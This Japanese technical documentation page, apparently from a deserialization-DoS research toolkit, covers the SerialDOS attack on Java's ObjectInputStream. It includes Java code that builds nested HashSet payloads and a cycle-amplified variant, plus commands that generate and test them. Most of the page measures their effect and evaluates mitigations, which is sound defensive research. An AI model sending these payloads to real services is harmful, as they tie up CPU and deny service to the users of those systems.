---
title: Java における SerialDOS
source-commit: ed04ae64a7fd
---

識別子：`java/jdk/serialdos`

このページでは、Java に組み込まれたシリアライザ `jdk`（`java.io.ObjectInputStream`）で SerialDOS を実現します。ノードになるクラスは Java のハッシュ値の契約だけで決まるので、それらを再構築する Java のどのシリアライザにも当てはまります。トランポリン、ペイロードの形式、対策は `jdk` のものです。

## 実現方法

Java では、標準ライブラリのコレクションだけで [SerialDOS](README.ja.md#仕組み) のグラフを作れます。グラフは `java.io.ObjectOutputStream` で書き出し、クラスパス上のほかのものは必要ありません。Coekaerts による元のペイロード[[1]](#参考文献)では、すべてのコレクションが `java.util.HashSet` で、幅は 2 です。

[要件](README.ja.md#要件)は次のように満たされます。

- **多対多パターン**：[`ObjectOutputStream`](../../runtimes/java/jdk.ja.md#逆直列化の仕組み) は各コレクションを一度だけ書き、以降は後方参照で指します。そのため、幅 2 のペイロードは1段あたり約 57 バイトしか増えません。
- **child-recursive なメソッド**：ノードのクラスの `hashCode()` です。`Set` と `List` の契約は、ハッシュ値を要素から定義しています[[9]](#参考文献)[[10]](#参考文献)。`java.util` の実装は、呼び出しのたびに要素をたどって計算します[[6]](#参考文献)。
- **トランポリン**：ハッシュに基づくコレクションの `readObject` メソッドです。各要素やキーをハッシュテーブルへ入れるので、その `hashCode()` を呼び出します[[5]](#参考文献)。

### ノード

呼び出しのたびに要素からハッシュ値を計算するコレクションなら、どれでもノードになります（[ハッシュと等価性](../../runtimes/java/README.ja.md#ハッシュと等価性)を参照）。`HashSet`、`ArrayList`、`LinkedList` など `java.util` の Set と List のほか、同じ契約に従うほかのライブラリのコレクションも含まれます。

### トランポリン

標準ライブラリでは、逆直列化の際に要素やキーをハッシュテーブルへ入れるコレクションがトランポリンになります。`HashSet`、`LinkedHashSet`、`HashMap`、`LinkedHashMap`、`Hashtable`、`Properties`、`ConcurrentHashMap` がそれにあたります。Java 9 以降では、`ImmutableCollections$SetN` と `ImmutableCollections$MapN` もトランポリンです。Map の場合、ノードはそのキーです。これらをフィールドに持つクラスも、そのフィールドと一緒に再構築されるので、トランポリンになります。逆直列化の際にどのコレクションがハッシュ、比較、等価性の判定をするかは、[`jdk` のページ](../../runtimes/java/jdk.ja.md#再構築中のコールバック)にまとめています。

dsdos が提供するノードとトランポリンのクラス（[Java 向けの dsdos](../../../tools/java/README.md#parameters-of-javajdkserialdos)）は、どの組み合わせでも Java 8、11、17、21、25 で逆直列化され、再帰します。クラスの選択が主に効くのは、[クラスの許可リスト](#クラスを制限する)に対してです。処理量も定数倍変わります。ハッシュに基づくノードは再構築の際に自分の要素もハッシュしますが、List のノードはしません。

元のペイロードを逆直列化している最中のスレッドダンプは、次の呼び出し経路を示します。`AbstractSet.hashCode` が段ごとに1回ずつ繰り返されます。

```
java.util.AbstractSet.hashCode(AbstractSet.java:124)
...
java.util.AbstractSet.hashCode(AbstractSet.java:124)
java.util.HashMap.hash(HashMap.java:338)
java.util.HashMap.put(HashMap.java:618)
java.util.HashSet.readObject(HashSet.java:354)
...
java.io.ObjectInputStream.readObject(...)
```

### ペイロードの組み立て

ペイロードは、コレクションの公開メソッドで組み立て、`ObjectOutputStream` で書き出せます。次の断片は、[仕組み](README.ja.md#仕組み)のグラフを `HashSet` で、幅 `width`、深さ `depth` で組み立てます。

```java
Set<Object> root = new HashSet<>();
List<Set<Object>> parents = List.of(root);
for (int level = 0; level < depth; level++) {
    List<Set<Object>> nodes = new ArrayList<>();
    for (int i = 0; i < width; i++) {
        Set<Object> node = new HashSet<>();
        if (i > 0) node.add("marker" + i);  // unequal to its siblings
        nodes.add(node);
    }
    for (Set<Object> parent : parents) parent.addAll(nodes);
    parents = nodes;
}
new ObjectOutputStream(out).writeObject(root);
```

グラフはルートから下へ組み立てます。この順序なら、組み立ての途中で指数的なハッシュ値を計算せずに済みます。各 Set は、`marker` しか持たないうちに親へ加わり、その下の段は後から加わります。そのため、親は古いハッシュ値で選んだバケットに子を置いたままになりますが、問題はありません。ストリームはバケットを記録せず、`readObject` がすべての要素をハッシュし直すからです。

`marker` が必要なのは、ハッシュに基づくコレクションの直下だけです。このようなコレクションは等しい要素を1つしか保持せず、同じ段の Set は組み立ての途中では等しいからです。元のペイロードも、同じ理由で新しい2つの Set の一方に文字列 `"foo"` を加えています[[1]](#参考文献)。List の下では `marker` は不要です。

### 循環による増幅

*Turtles all the way down* [[2]](#参考文献)の[循環](README.ja.md#循環による増幅)では、ルートとグラフの間にコレクション `self` を1つ加えます。`self` は、ルートの代わりにグラフの最初の段を保持し、最後に自分自身を保持します。

![参照のスロットとして描いたコレクション s。SerialDOS のグラフの最初の段を参照した後、自分自身を参照する](cycle.svg)

次の断片は、`self` に `ArrayList` を使ってこれを組み立てます。

```java
List<Object> self = new ArrayList<>();
Set<Object> root = new HashSet<>();
root.add(self);                                    // while self is still empty
List<Collection<Object>> parents = List.of(self);  // self holds the first level
for (int level = 0; level < depth; level++) {
    List<Collection<Object>> nodes = new ArrayList<>();
    for (int i = 0; i < width; i++) {
        Set<Object> node = new HashSet<>();
        if (i > 0) node.add("marker" + i);
        nodes.add(node);
    }
    for (Collection<Object> parent : parents) parent.addAll(nodes);
    parents = nodes;
}
self.add(self);                                    // finally itself
```

ルートを再構築すると `self` がハッシュされ、そこから始まる再帰の各段がグラフ全体をハッシュします。逆直列化は最後に `java.lang.StackOverflowError` で終わります。Java 21 では、幅 3、深さ 10 のこのグラフに 3.7 秒かかりました。`self` のない同じグラフは 2 ミリ秒でした。

`self` は、自分自身より先にグラフをたどる必要があります。List と `LinkedHashSet` は挿入の順序でたどるので、`self` を最後に加えれば十分です。ハッシュに基づく `self` は、受け取った要素をハッシュします。そのため、下の Set がまだほとんど空のうち、つまり最初の段の直後に自分自身を受け取る必要があります。`HashSet` では、順序がハッシュ値によって決まります。幅 2 のとき、深さ 12 は増幅されずに 27 ミリ秒で `StackOverflowError` になりました。深さ 14 と 16 は増幅されました。

## 再現

dsdos は、ペイロードを生成し、子プロセスでテストします。次のコマンドは、元のペイロードを生成し、浅いペイロード、ほかのクラス、幅の広いグラフ、循環をそれぞれテストします。

```bash
./dsdos java generate java/jdk/serialdos --param depth=100 --out serialdos.bin
./dsdos java test java/jdk/serialdos --param depth=26
./dsdos java test java/jdk/serialdos --param node=linkedlist --param trampoline=hashtable --param width=8 --param depth=9
./dsdos java test java/jdk/serialdos --param node=arraylist --param cycle=self --param width=3 --param depth=10
```

dsdos のパラメータ構成は、[Java 向けの dsdos](../../../tools/java/README.md#parameters-of-javajdkserialdos) で説明しています。`node`、`trampoline`、`width`、`depth`、`cycle`、`marker` で、上で説明したグラフの各部分を選びます。選択肢は `./dsdos java describe java/jdk/serialdos` で一覧できます。ほかの JDK のバージョンは、別の `JDK_VERSION` でイメージをビルドすればテストできます。

## 影響

ペイロードを逆直列化すると、スレッドを1つ占有し、そのスレッドが CPU コアを1つ使い切ります。CPU 時間は幅 $w$、深さ $n$ に対して $w^n$ で増え、メモリ使用量は変わりません。現実的な大きさのペイロードでは、逆直列化は終わりません。

### 観測結果

すべての結果は、OpenJDK 21.0.13（Temurin）上の `test` で測定しました。コンテナは 1 CPU（Intel Xeon @ 2.30 GHz）とメモリ 1 GiB に制限し、ヒープの上限は 512 MiB です。逆直列化するプロセスの常駐メモリのピークは、どの実行でも 39〜45 MiB でした。時間は `readObject` の前後で測り、JVM の起動は含みません。参照数は、直列化のフィルタが `maxrefs` のために数える値です。オブジェクトと後方参照数で、クラス記述子への後方参照も含みます。

元の形（`HashSet` のノードとトランポリン、幅 2）：

| 深さ | ペイロード（バイト） | 参照数 | 結果 | 時間（ミリ秒） |
|---:|---:|---:|---|---:|
| 20 | 1,184 | 100 | completed | 134 |
| 22 | 1,298 | 110 | completed | 295 |
| 24 | 1,412 | 120 | completed | 889 |
| 26 | 1,526 | 130 | completed | 3,039 |
| 28 | 1,640 | 140 | completed | 11,761 |
| 30 | 1,754 | 150 | completed | 46,329 |
| 100 | 5,744 | 500 | timeout | > 120,000 |

同じ条件で、Java 8u514、11.0.33、17.0.21、25.0.5 は深さ 26 で 2.7〜3.1 秒かかりました。

ほかのノードのクラス（`HashSet` のトランポリン、幅 2）：

| ノード | 深さ 24（ミリ秒） | 深さ 26（ミリ秒） |
|---|---:|---:|
| `HashSet` | 872 | 3,176 |
| `LinkedHashSet` | 694 | 2,429 |
| `Vector` | 908 | 3,330 |
| `LinkedList` | 250 | 689 |
| `ArrayList` | 189 | 482 |
| `CopyOnWriteArrayList` | 182 | 463 |

`HashSet` のノードでは、ほかのトランポリンもほぼ同じ時間でした。対象は `LinkedHashSet`、`HashMap`、`LinkedHashMap`、`Hashtable`、`ConcurrentHashMap` です。深さ 24 で 888〜912 ミリ秒、深さ 26 で 3,090〜3,201 ミリ秒でした。`ArrayList` のノードと `HashMap` のトランポリンでは、深さ 28 で 1,565 ミリ秒、深さ 30 で 6,239 ミリ秒でした。

より大きな幅（`HashSet` のノードとトランポリン）：

| 幅 | 深さ | ペイロード（バイト） | 参照数 | 結果 | 時間（ミリ秒） |
|---:|---:|---:|---:|---|---:|
| 4 | 12 | 1,865 | 218 | completed | 473 |
| 4 | 13 | 2,021 | 237 | completed | 1,596 |
| 8 | 8 | 3,581 | 514 | completed | 405 |
| 8 | 9 | 4,057 | 585 | completed | 2,429 |
| 16 | 6 | 8,465 | 1,388 | completed | 379 |
| 16 | 7 | 10,067 | 1,659 | completed | 4,418 |
| 16 | 8 | 11,669 | 1,930 | timeout | > 60,000 |

循環あり（`cycle=self`、`HashSet` のトランポリン）。同じグラフについて、循環の有無を並べています。

| ノード | 幅 | 深さ | 循環 | ペイロード（バイト） | 結果 | 時間（ミリ秒） |
|---|---:|---:|---|---:|---|---:|
| `ArrayList` | 2 | 16 | none | 848 | completed | 87 |
| `ArrayList` | 2 | 16 | self | 870 | `StackOverflowError` | 6,617 |
| `LinkedHashSet` | 2 | 16 | none | 977 | completed | 41 |
| `LinkedHashSet` | 2 | 16 | self | 1,003 | `StackOverflowError` | 12,526 |
| `HashSet` | 2 | 16 | none | 939 | completed | 88 |
| `HashSet` | 2 | 16 | self | 965 | `StackOverflowError` | 16,753 |
| `ArrayList` | 3 | 10 | none | 950 | completed | 88 |
| `ArrayList` | 3 | 10 | self | 972 | `StackOverflowError` | 4,746 |

幅 3、深さ 10 の増幅は、ほかのバージョンでも同じでした。循環ありでは Java 8、11、17、25 で 4.6〜6.1 秒、循環なしでは 64〜89 ミリ秒です。

## 対策

### 信頼できないデータを逆直列化しない

信頼できない入力に `ObjectInputStream` を使わないことは、ペイロードの形に左右されない唯一の対策です。以下のほかの対策は、どれも何らかのペイロードを通します。

### jdk では使えない対策

手法の対策のうち4つは、`jdk` と標準のコレクションでは適用できません。

**[child-recursive なメソッドを避ける](README.ja.md#child-recursive-なメソッドを避ける)** ことは、標準のコレクションではできません。`Set` と `List` の契約はハッシュ値を要素から定義しており[[9]](#参考文献)[[10]](#参考文献)、`java.util` の実装は呼び出しのたびにキャッシュせず計算し直します[[6]](#参考文献)。アプリケーションがこの対策を適用できるのは、自分のクラスだけです。たとえば、コレクションを保持するフィールドを `hashCode()` から外します。これが役に立つのは、フィルタが標準のコレクションを拒否し、それらがノードになれない場合だけです。

**[同一性で比較するハッシュテーブルを使う](README.ja.md#同一性で比較するハッシュテーブルを使う)** ことは、既存のコレクションではできません。`java.util` のハッシュに基づくコレクションはキーを等価性で比較し、その `readObject` はアプリケーションからは変えられません。`IdentityHashMap` はキーを同一性で比較し、逆直列化の際にキーのメソッドを呼びません。しかし、意味の異なる別のクラスなので[[7]](#参考文献)、既存の型の `HashSet` や `HashMap` を置き換えられません。

**[共有参照を拒否する](README.ja.md#共有参照を拒否する)** ことは、フィルタではできません。`ObjectInputStream` は共有参照を必ず保持します。フィルタは後方参照ごとに呼ばれますが、クラスの情報はなく、クラス記述子への後方参照と区別できません。Java 21 では、オブジェクトを共有しない2つの `HashSet` のストリームでも、このような呼び出しが2回ありました。後方参照を拒否するフィルタは、ほとんどすべてのストリームを拒否します。

**[経路の数を数える](README.ja.md#経路の数を数える)** ことも、フィルタではできません。フィルタの各呼び出しが知るのは、1つのオブジェクトのクラス、配列の長さ、入れ子の深さ、それまでの参照数と読んだバイト数だけです[[3]](#参考文献)（[型の検証](../../runtimes/java/jdk.ja.md#型の検証)を参照）。経路を数えるにはグラフ全体が必要ですが、グラフ全体がそろうのはハッシュ値を計算し終えた後です。

### クラスを制限する

[`ObjectInputFilter`](../../runtimes/java/jdk.ja.md#型の検証)[[3]](#参考文献) の許可リストでペイロードを止められるのは、ノードとトランポリンの組み合わせを1つも受け付けない場合だけです。次の3つの許可リストは、どれもペイロードを通します。

```
java.util.HashSet;java.util.Map$Entry;!*
java.util.Hashtable;java.util.LinkedList;java.util.Map$Entry;!*
java.util.HashMap;java.util.ArrayList;java.util.Map$Entry;java.lang.Object;!*
```

1つ目は、元のペイロードを通します。2つ目は、`Hashtable` の下の `LinkedList` のノードを通します（深さ 26 で 679 ミリ秒）。3つ目は、`HashMap` の下の `ArrayList` のノードを通します（深さ 26 で 497 ミリ秒）。

許可リストは、コレクションそのものに加えて、各コレクションがフィルタに見せるクラスも受け付ける必要があります。そのクラスはコレクションごとに異なります。攻撃者は、それらも含めて許可リストが受け付ける組み合わせを選びます。

- `ConcurrentHashMap` 以外のハッシュに基づくクラスは、`readObject` の中で `java.util.Map$Entry` の配列を検証させます。フィルタはこの配列を、要素の型で照合します。
- `ArrayList`、`Vector`、`CopyOnWriteArrayList` では、フィルタが `java.lang.Object` の配列を検査します。`LinkedList` では検査しません。
- `ConcurrentHashMap` は、`ConcurrentHashMap$Segment` とその配列を持ち込みます。`ReentrantLock` のクラス群も持ち込みます。これらは互換性のため、直列化形式に含まれています。

これらの配列のクラスを拒否しても、対策にはなりません。`java.util.Map$Entry` や `java.lang.Object` がなければ、上の許可リストはペイロードを拒否します。しかし、`HashSet`、`HashMap`、`ArrayList` を含む正当なストリームもすべて拒否します。実質的に、これらのコレクションを受け付けなくなるということです。許可リストが SerialDOS を止めるのは、ハッシュに基づく Set や Map を1つも受け付けない場合か、内容によってハッシュ値が決まるコレクションを1つも受け付けない場合だけです。

### グラフの大きさを制限する

JEP 290 のフィルタでは、入れ子の深さ（`maxdepth`）、参照数（`maxrefs`）、ストリームのサイズ（`maxbytes`）を制限できます（[複雑さの制限](../../runtimes/java/jdk.ja.md#複雑さの制限)を参照）。SerialDOS に対して `maxdepth` と `maxrefs` で処理量を抑えられるのは、両方を組み合わせ、通常のデータが必要とする値よりはるかに低くした場合だけです。

フィルタから見ると、深さ $n$ のペイロードの入れ子は $n + 1$ 段です。循環があれば1段増えます。`Vector` のノードでは2倍になります。`Vector` は要素の配列をオブジェクトとして書き出すからです。幅 2 では、フィルタが数える参照は1段あたり5個です（[観測結果](#観測結果)を参照）。

どちらか一方の制限だけでは、処理量に上限はかかりません。

- `maxdepth=10` は元のペイロードを拒否しました。しかし、幅 16・深さ 9 の 13 KB のペイロードは受け付け、これは 20 秒以内に終わりませんでした。
- `maxrefs=1000` は深さ 100 の元のペイロードを受け付け、これは 20 秒以内に終わりませんでした。

両方を組み合わせると、処理量は両方に収まる最大のグラフで決まり、そこに循環の増幅が掛かります。

- `maxdepth=10;maxrefs=100` は、幅 8・深さ 9 を 72 ミリ秒以内に拒否しました。幅 3・深さ 8 は通り、29 ミリ秒で完了しました。同じ形の `ArrayList` のノードに循環を加えると、`StackOverflowError` まで 612 ミリ秒かかりました。
- `maxdepth=12;maxrefs=200` は、`ArrayList` のノードの幅 4・深さ 10 を受け付けました。循環なしでは 86 ミリ秒で完了し、循環ありでは 60 秒以内に終わりませんでした（1,452 バイト）。
- `maxdepth=15;maxrefs=500` は、循環ありの幅 3・深さ 13 を受け付け、これは 60 秒以内に終わりませんでした。
- `maxdepth=10;maxrefs=10000` は、循環なしでも幅 16・深さ 9 を受け付け、これは 20 秒以内に終わりませんでした。

コストを1秒未満に抑えたのは、最初の組み合わせだけです。この組み合わせは、10段より深いストリームや、オブジェクトと参照が合わせて100を超えるストリームをすべて拒否します。したがって、制限は入力点ごとに、そこが受け取る最大の正当なストリームから決め、循環を加えたペイロードで確かめる必要があります。`StackOverflowError` を捕捉しても役に立ちません。この例外が投げられるのは、処理が済んだ後だからです。

サイズの制限（`maxbytes`）は、有効な対策になりません。ペイロードが小さいうえ、内側のコレクションはストリームの残りを読んでいる途中でハッシュされます。`maxbytes=1500` を設定しても、深さ 28 の元のペイロードが拒否されるまでに約1秒の計算が行われました。

配列の長さの制限（`maxarray`）は、SerialDOS に対して何も加えません。コレクションが検証させる配列の長さは要素の数から決まるので、短いままです。

コンテキストに応じたフィルタ（`jdk.serialFilterFactory`、JEP 415 [[4]](#参考文献)）を使うと、入力点ごとの制限を現実的に設定できます。アプリケーションが、ストリームごとに異なる許可リストと制限を適用できるからです。すべてのストリームに `maxdepth=10;maxrefs=100` を合成するファクトリは、Java 17、21、25 で幅 8・深さ 9 を拒否し、深さ 8 を受け付けました。Java 11 にはファクトリがありません。このプロパティは警告なしに無視され、同じペイロードは 2,261 ミリ秒で完了しました。Java 8 と 11 で選べるのは、プロセス全体のフィルタかストリームごとのフィルタだけです。

### 時間を制限する

Java 21 以降では、プロセス内のタイムアウトで処理は止まりません。止められるのは、別のプロセスか、ハッシュ値を計算するメソッドに差し込んだ確認だけです。

**協調的な取り消し**が、実行中のスレッドを止める Java の方法です（[計算の停止](../../runtimes/java/README.ja.md#計算の停止)を参照）。しかし、`AbstractSet.hashCode()` は割り込みを確認しません。次の断片は、タイムアウトの後で `cancel(true)` によりワーカーに割り込みます[[11]](#参考文献)。

```java
ExecutorService pool = Executors.newSingleThreadExecutor();
Future<Object> result = pool.submit(() -> new ObjectInputStream(in).readObject());
try {
    result.get(2, TimeUnit.SECONDS);
} catch (TimeoutException e) {
    result.cancel(true);  // interrupts the worker
}
```

Java 21 で深さ 40 の元のペイロードを使うと、`cancel(true)` は `true` を返しました。しかしワーカーは実行可能な状態のままで、その後の5秒間に 4.9 秒の CPU 時間を使いました。

**強制終了**の `Thread.stop()` は、Java 8、11、17 ではこのスレッドを止めました。一方、Java 21 と 25 では `UnsupportedOperationException` を投げます。

**別のプロセス**で逆直列化し、時間の上限を超えたら強制終了すれば、どの Java のバージョンでも処理は止まります。その代わり、プロセスの起動かワーカープロセスのプールが必要です。逆直列化したオブジェクトは、別の形でアプリケーションへ渡す必要があります。

**確認の差し込み**により、プロセス内でもタイムアウトが効くようになります。*SecureObjectInputStream*[[2]](#参考文献) のように、割り込みの確認をメソッドに差し込む方法です。ただし、止まるのは確認を差し込んだメソッドだけです。仕組みは次のとおりです。

1. 逆直列化は、専用のスレッドファクトリが作るワーカースレッドで実行します。
2. タイムアウトすると、ワーカーに割り込みます。
3. 標準ライブラリに織り込んだ AspectJ のアスペクトが（織り込みとは、アスペクトの処理を既存のクラスへ差し込むことです）、`java.util` のすべての `hashCode()` の冒頭で確認します。現在のスレッドがワーカーで、割り込まれていれば、非チェック例外を投げます。

Java 21 で、この方法を再現しました（[`examples/java/aspectj-timeout`](../../../examples/java/aspectj-timeout/README.md)）。アスペクト `before(): execution(int java.util.*.hashCode())` を、AspectJ 1.9.27[[8]](#参考文献) で `java.util` のクラスに織り込みました。織り込んだクラスは `--patch-module java.base=...` で読み込みました。ワーカーは、ファクトリが設定したスレッド名で識別しました。2秒後に割り込んだ逆直列化の結果は、次のとおりです。

- 深さ 40 の元のペイロードで織り込みなしの場合、ワーカーは割り込み後の3秒間に 2,957 ミリ秒の CPU を使いました。
- 織り込みありの場合、同じ期間の使用は 0 ミリ秒でした。次の `hashCode()` が例外を投げ、逆直列化が終わりました。
- 織り込みありでも、ファクトリが作ったのではないスレッドでは 2,938 ミリ秒でした。ガードがサンドボックス外のスレッドを対象外にするので、アプリケーションのほかのコードには影響しません。
- 織り込みありで深さ 60 のペイロードの場合、`ArrayList` のノードは止まりました（0 ミリ秒）。一方、`CopyOnWriteArrayList` のノードは止まりませんでした（2,972 ミリ秒）。このクラスは `java.util.concurrent` にあり、ポイントカット `java.util.*` に一致しないからです。

最後の例が、この対策の主な制約です。止まるのは、ポイントカットが指定する child-recursive なメソッドだけです。攻撃者は、クラスパス上のサードパーティライブラリのクラスも含め、その外にあるノードのクラスを選びます。そのため、ポイントカットは、フィルタが受け付ける内容ベースのハッシュ値を持つすべてのクラスを覆う必要があります。また、この対策は `java.base` のバイトコードを書き換えます。Java 9 以降では `--patch-module`（または改変した実行時イメージ）が必要で、JDK を更新するたびにやり直しが必要です。この再現でのオーバーヘッドは実行ごとのばらつきの範囲内で、深さ 22 のペイロードの逆直列化は、織り込みありで 171〜233 ミリ秒、なしで 177〜208 ミリ秒でした。一方、論文は DaCapo ベンチマークで最大 37% を測定しています[[2]](#参考文献)。

## 参考文献

1. Wouter Coekaerts, *SerialDOS*, 2015: <https://gist.github.com/coekie/a27cc406fc9f3dc7a70d>
2. Jens Dietrich et al., *Evil Pickles: DoS Attacks Based on Object-Graph Engineering*, ECOOP 2017, sections 2 and 5: <https://doi.org/10.4230/LIPIcs.ECOOP.2017.10>
3. JEP 290, *Filter Incoming Serialization Data*: <https://openjdk.org/jeps/290>
4. JEP 415, *Context-Specific Deserialization Filters*: <https://openjdk.org/jeps/415>
5. `java.util.HashSet` source (OpenJDK): <https://github.com/openjdk/jdk/blob/master/src/java.base/share/classes/java/util/HashSet.java>
6. `java.util.AbstractSet` source (OpenJDK): <https://github.com/openjdk/jdk/blob/master/src/java.base/share/classes/java/util/AbstractSet.java>
7. `java.util.IdentityHashMap` (Java SE API): <https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/util/IdentityHashMap.html>
8. AspectJ: <https://eclipse.dev/aspectj/>
9. `java.util.Set.hashCode()` (Java SE API): <https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/util/Set.html#hashCode()>
10. `java.util.List.hashCode()` (Java SE API): <https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/util/List.html#hashCode()>
11. `java.util.concurrent.Future.cancel(boolean)` (Java SE API): <https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/util/concurrent/Future.html#cancel(boolean)>
